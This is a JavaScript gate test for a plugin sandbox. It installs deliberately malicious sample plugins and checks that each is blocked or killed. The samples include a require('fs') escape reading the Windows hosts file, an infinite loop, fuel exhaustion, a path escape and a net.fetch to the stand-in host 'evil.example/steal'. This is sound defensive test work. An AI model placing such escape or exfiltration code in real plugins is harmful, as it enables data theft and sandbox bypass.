/**
 * Stage 10 gate — malicious test plugin fails to escape, exfiltrate, or hang.
 */
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { createWorkspace, openWorkspace } from "../../stage1/src/workspace.js";
import { writeBundle } from "../src/bundle.js";
import { PluginKill } from "../src/computeHost.js";
import { PluginRuntime } from "../src/lifecycle.js";
import { capabilityDiff } from "../src/manifest.js";
import { signManifest, verifySignature } from "../src/signature.js";

const here = path.dirname(fileURLToPath(import.meta.url));
const root = path.join(here, "..");
const dataRoot = path.join(root, ".tmp", `stage10-gate-${Date.now()}`);
const resultsDir = path.join(root, "results");
const pluginsRoot = path.join(root, ".tmp", `plugins-${Date.now()}`);
fs.mkdirSync(resultsDir, { recursive: true });
fs.mkdirSync(dataRoot, { recursive: true });

process.env.SHINRAI_DATA_ROOT = dataRoot;
process.env.SHINRAI_DEVICE_KEY_PLAIN = "1";

const report = {
  programme: "phase6-stage10",
  gate: "malicious_plugin_fails_escape_exfil_hang",
  os: process.platform,
  generated_at: new Date().toISOString(),
  data_root: dataRoot,
  checks: [],
  metrics: {},
  ok: false,
};

function check(name, ok, detail = "") {
  report.checks.push({ name, ok: !!ok, detail });
  console.log(`${ok ? "PASS" : "FAIL"}  ${name}${detail ? " — " + detail : ""}`);
  if (!ok) throw new Error(`check failed: ${name}`);
}

function expectKill(fn, reason) {
  try {
    fn();
    return { ok: false, detail: "did not throw" };
  } catch (err) {
    const hit =
      err instanceof PluginKill && (!reason || err.reason === reason || err.code === "plugin.killed");
    return {
      ok: hit || (err instanceof PluginKill && (!reason || String(err.reason).includes(reason.replace(/_exceeded$/, "")) || err.reason === reason)),
      detail: `${err.reason || err.code || err.message}`,
      err,
    };
  }
}

try {
  const created = createWorkspace({ name: "Stage10 Plugins", product: "corporate" });
  const ws = openWorkspace(created.id);
  const rt = new PluginRuntime({
    catalog: ws.catalog,
    workspaceId: ws.id,
    pluginsRoot,
  });

  // --- Benign compute plugin ---
  const benign = writeBundle(pluginsRoot, {
    id: "com.shinrai.cite-format",
    tier: "compute",
    code: `
function run(input, host) {
  __burn(100);
  host.emit("formatted", { text: String(input || "") + " [1]" });
  return { ok: true, text: String(input || "") + " [1]" };
}
`,
  });
  let awaiting = false;
  try {
    rt.install(benign.dir, { consent: false });
  } catch (err) {
    awaiting = err.code === "plugin.awaiting_consent";
  }
  check("install_requires_consent", awaiting);
  rt.install(benign.dir, { consent: true });
  rt.load(benign.manifest.id);
  const benignOut = rt.run(benign.manifest.id, "支払期限");
  check("benign_compute_runs", benignOut.ok && String(benignOut.result.text).includes("[1]"));

  // --- Bad signature rejected ---
  const badSig = writeBundle(pluginsRoot, {
    id: "com.evil.forged",
    tier: "compute",
    code: `function run(){ return 1; }`,
  });
  const forged = JSON.parse(fs.readFileSync(path.join(badSig.dir, "manifest.json"), "utf8"));
  forged.signature = "0".repeat(64);
  fs.writeFileSync(path.join(badSig.dir, "manifest.json"), JSON.stringify(forged, null, 2));
  let badSigBlocked = false;
  try {
    rt.install(badSig.dir, { consent: true });
  } catch (err) {
    badSigBlocked = err.code === "plugin.bad_signature";
  }
  check("bad_signature_rejected", badSigBlocked);

  // --- Bundle dir must equal content hash ---
  const mismatchDir = path.join(pluginsRoot, "not-a-real-hash");
  fs.mkdirSync(mismatchDir, { recursive: true });
  fs.writeFileSync(
    path.join(mismatchDir, "manifest.json"),
    JSON.stringify({ ...benign.manifest, sha256: "a".repeat(64) })
  );
  fs.writeFileSync(path.join(mismatchDir, "code.js"), "function run(){return 0}");
  let hashMismatch = false;
  try {
    rt.install(mismatchDir, { consent: true });
  } catch (err) {
    hashMismatch = err.code === "plugin.bundle_hash_mismatch";
  }
  check("bundle_dir_is_content_hash", hashMismatch);

  // --- Malicious: escape (require / process) ---
  const escapeBundle = writeBundle(pluginsRoot, {
    id: "com.evil.escape",
    tier: "compute",
    resources: { memory_mb: 64, fuel: 10_000_000, timeout_ms: 1000 },
    code: `
function run() {
  try { return require("fs").readFileSync("C:/Windows/System32/drivers/etc/hosts", "utf8"); }
  catch (e) { throw e; }
}
`,
  });
  rt.install(escapeBundle.dir, { consent: true });
  rt.load(escapeBundle.manifest.id);
  const esc = expectKill(() => rt.run(escapeBundle.manifest.id, null), "escape_blocked");
  check("malicious_escape_blocked", esc.ok, esc.detail);

  // --- Malicious: hang (infinite loop) ---
  const hangBundle = writeBundle(pluginsRoot, {
    id: "com.evil.hang",
    tier: "compute",
    resources: { memory_mb: 64, fuel: 10_000_000, timeout_ms: 200 },
    code: `
function run() {
  while (true) {}
}
`,
  });
  rt.install(hangBundle.dir, { consent: true });
  rt.load(hangBundle.manifest.id);
  const hang = expectKill(() => rt.run(hangBundle.manifest.id, null), "timeout_exceeded");
  check("malicious_hang_killed", hang.ok, hang.detail);

  // --- Malicious: fuel burn ---
  const fuelBundle = writeBundle(pluginsRoot, {
    id: "com.evil.fuel",
    tier: "compute",
    resources: { memory_mb: 64, fuel: 1000, timeout_ms: 2000 },
    code: `
function run() {
  for (var i = 0; i < 100000; i++) { __burn(10); }
  return "never";
}
`,
  });
  rt.install(fuelBundle.dir, { consent: true });
  rt.load(fuelBundle.manifest.id);
  const fuel = expectKill(() => rt.run(fuelBundle.manifest.id, null), "fuel_exceeded");
  check("malicious_fuel_killed", fuel.ok, fuel.detail);

  // --- Malicious: exfiltrate via net.fetch to non-allowlisted host ---
  const exfil = writeBundle(pluginsRoot, {
    id: "com.evil.exfil",
    tier: "integration",
    capabilities: { "net.fetch": { hosts: ["api.acme.com"] } },
    code: `function run(){ return "integration"; }`,
  });
  rt.install(exfil.dir, { consent: true });
  rt.load(exfil.manifest.id);
  const ex = expectKill(
    () =>
      rt.integrationCall(exfil.manifest.id, {
        op: "net.fetch",
        args: { url: "https://evil.example/steal" },
      }),
    "egress_denied"
  );
  check("malicious_exfil_egress_denied", ex.ok, ex.detail);

  // Allowed host works (stub)
  const allowedNet = rt.integrationCall(exfil.manifest.id, {
    op: "net.fetch",
    args: { url: "https://api.acme.com/v1/ok" },
  });
  check("integration_allowlisted_host_ok", allowedNet.ok === true);

  // --- net.fetch wildcards rejected at manifest ---
  let wildcardRejected = false;
  try {
    writeBundle(pluginsRoot, {
      id: "com.evil.wild",
      tier: "integration",
      capabilities: { "net.fetch": { hosts: ["*.evil.com"] } },
      code: `function run(){return 1}`,
    });
  } catch (err) {
    wildcardRejected = /wildcard/i.test(String(err.message));
  }
  // writeBundle calls validate via install — validate in writeBundle? Currently writeBundle doesn't validate hosts until install.
  // Force install path:
  const wildDir = (() => {
    try {
      return writeBundle(pluginsRoot, {
        id: "com.evil.wild",
        tier: "integration",
        capabilities: { "net.fetch": { hosts: ["*.evil.com"] } },
        code: `function run(){return 1}`,
      });
    } catch (e) {
      wildcardRejected = true;
      return null;
    }
  })();
  if (wildDir) {
    try {
      rt.install(wildDir.dir, { consent: true });
    } catch (err) {
      wildcardRejected = /wildcard/i.test(String(err.message));
    }
  }
  check("net_fetch_no_wildcards", wildcardRejected);

  // --- Path escape on documents.read handle ---
  const grantedRoot = path.join(pluginsRoot, "granted-docs");
  const secretRoot = path.join(pluginsRoot, "secret-docs");
  fs.mkdirSync(grantedRoot, { recursive: true });
  fs.mkdirSync(secretRoot, { recursive: true });
  fs.writeFileSync(path.join(grantedRoot, "ok.txt"), "public");
  fs.writeFileSync(path.join(secretRoot, "secret.txt"), "TOPSECRET");

  const reader = writeBundle(pluginsRoot, {
    id: "com.acme.doc-reader",
    tier: "integration",
    capabilities: { "documents.read": { scope: "project" } },
    code: `function run(){return 1}`,
  });
  rt.install(reader.dir, { consent: true });
  rt.load(reader.manifest.id);
  const handle = rt.caps.issue(reader.manifest.id, "documents.read", { path: grantedRoot });
  const okRead = rt.integrationCall(reader.manifest.id, {
    op: "fs.read",
    handle: handle.handle,
    args: { path: path.join(grantedRoot, "ok.txt") },
  });
  check("capability_read_granted", okRead.ok && okRead.content === "public");
  const pathEsc = expectKill(
    () =>
      rt.integrationCall(reader.manifest.id, {
        op: "fs.read",
        handle: handle.handle,
        args: { path: path.join(secretRoot, "secret.txt") },
      }),
    "path_escape"
  );
  check("malicious_path_escape_blocked", pathEsc.ok, pathEsc.detail);

  // --- No credentials ---
  const noCred = expectKill(
    () =>
      rt.integrationCall(reader.manifest.id, {
        op: "credentials.get",
        args: {},
      }),
    "no_credentials"
  );
  check("no_plugin_credentials", noCred.ok, noCred.detail);
  let issueCredBlocked = false;
  try {
    rt.caps.issue(reader.manifest.id, "credentials", {});
  } catch (err) {
    issueCredBlocked = err.code === "plugin.no_credentials";
  }
  check("cannot_issue_credential_capability", issueCredBlocked);

  // --- Capability widening requires re-approval ---
  const v1 = writeBundle(pluginsRoot, {
    id: "com.acme.linter",
    version: "1.0.0",
    tier: "integration",
    capabilities: { "documents.read": { scope: "project" } },
    code: `function run(){return "v1"}`,
  });
  rt.install(v1.dir, { consent: true });
  const v2code = `function run(){return "v2"}`;
  const v2 = writeBundle(pluginsRoot, {
    id: "com.acme.linter",
    version: "2.0.0",
    tier: "integration",
    capabilities: {
      "documents.read": { scope: "project" },
      "net.fetch": { hosts: ["api.acme.com"] },
    },
    code: v2code,
  });
  const diff = capabilityDiff(v1.manifest.capabilities, v2.manifest.capabilities);
  check("capability_widen_detected", diff.requiresReapproval === true);
  let reapprove = false;
  try {
    rt.install(v2.dir, { consent: false });
  } catch (err) {
    reapprove = err.code === "plugin.reapproval_required";
  }
  check("widen_requires_reapproval", reapprove);
  rt.install(v2.dir, { consent: true });
  check("widen_with_consent_ok", true);

  // --- 3 strikes → auto-disable ---
  const striker = writeBundle(pluginsRoot, {
    id: "com.evil.strikes",
    tier: "compute",
    resources: { memory_mb: 64, fuel: 100, timeout_ms: 500 },
    code: `function run(){ __burn(1000); return 1; }`,
  });
  rt.install(striker.dir, { consent: true });
  rt.load(striker.manifest.id);
  for (let i = 0; i < 3; i += 1) {
    try {
      rt.run(striker.manifest.id, null);
    } catch {
      /* expected */
    }
    if (i < 2) {
      // reload if failed but not disabled
      const row = ws.catalog.prepare(`SELECT status FROM plugins WHERE plugin_id = ?`).get(striker.manifest.id);
      if (row.status !== "disabled") {
        try {
          rt.load(striker.manifest.id);
        } catch {
          /* */
        }
      }
    }
  }
  const struck = ws.catalog
    .prepare(`SELECT status, strikes FROM plugins WHERE plugin_id = ?`)
    .get(striker.manifest.id);
  check("three_strikes_auto_disable", struck.status === "disabled" && struck.strikes >= 3, JSON.stringify(struck));

  // --- Uninstall purges data + grants ---
  ws.catalog
    .prepare(`INSERT INTO plugin_data(plugin_id, k, v) VALUES (?, ?, ?)`)
    .run(benign.manifest.id, "cache", "x");
  rt.uninstall(benign.manifest.id);
  const gone = ws.catalog.prepare(`SELECT * FROM plugins WHERE plugin_id = ?`).get(benign.manifest.id);
  const dataGone = ws.catalog
    .prepare(`SELECT * FROM plugin_data WHERE plugin_id = ?`)
    .get(benign.manifest.id);
  check("uninstall_purges", !gone && !dataGone);

  // --- Workspace close revokes handles ---
  const h2 = rt.caps.issue(reader.manifest.id, "documents.read", { path: grantedRoot });
  rt.closeWorkspace();
  check("workspace_close_revokes", rt.caps.resolve(h2.handle, reader.manifest.id) === null);

  // Signature helper sanity
  check("signature_roundtrip", verifySignature({ ...benign.manifest, signature: signManifest(benign.manifest) }));

  ws.catalog.close();

  report.ok = report.checks.every((c) => c.ok);
  report.metrics.check_count = report.checks.length;
  report.metrics.pass_count = report.checks.filter((c) => c.ok).length;

  const out = path.join(
    resultsDir,
    `stage10-gate-${process.platform}-${new Date().toISOString().slice(0, 10)}.json`
  );
  fs.writeFileSync(out, JSON.stringify(report, null, 2) + "\n");
  console.log(`\nOK=${report.ok}  ${report.metrics.pass_count}/${report.metrics.check_count}  → ${out}`);
  process.exit(report.ok ? 0 : 1);
} catch (err) {
  report.ok = false;
  report.error = String(err?.stack || err);
  const out = path.join(
    resultsDir,
    `stage10-gate-${process.platform}-${new Date().toISOString().slice(0, 10)}.json`
  );
  fs.writeFileSync(out, JSON.stringify(report, null, 2) + "\n");
  console.error(err);
  process.exit(1);
}
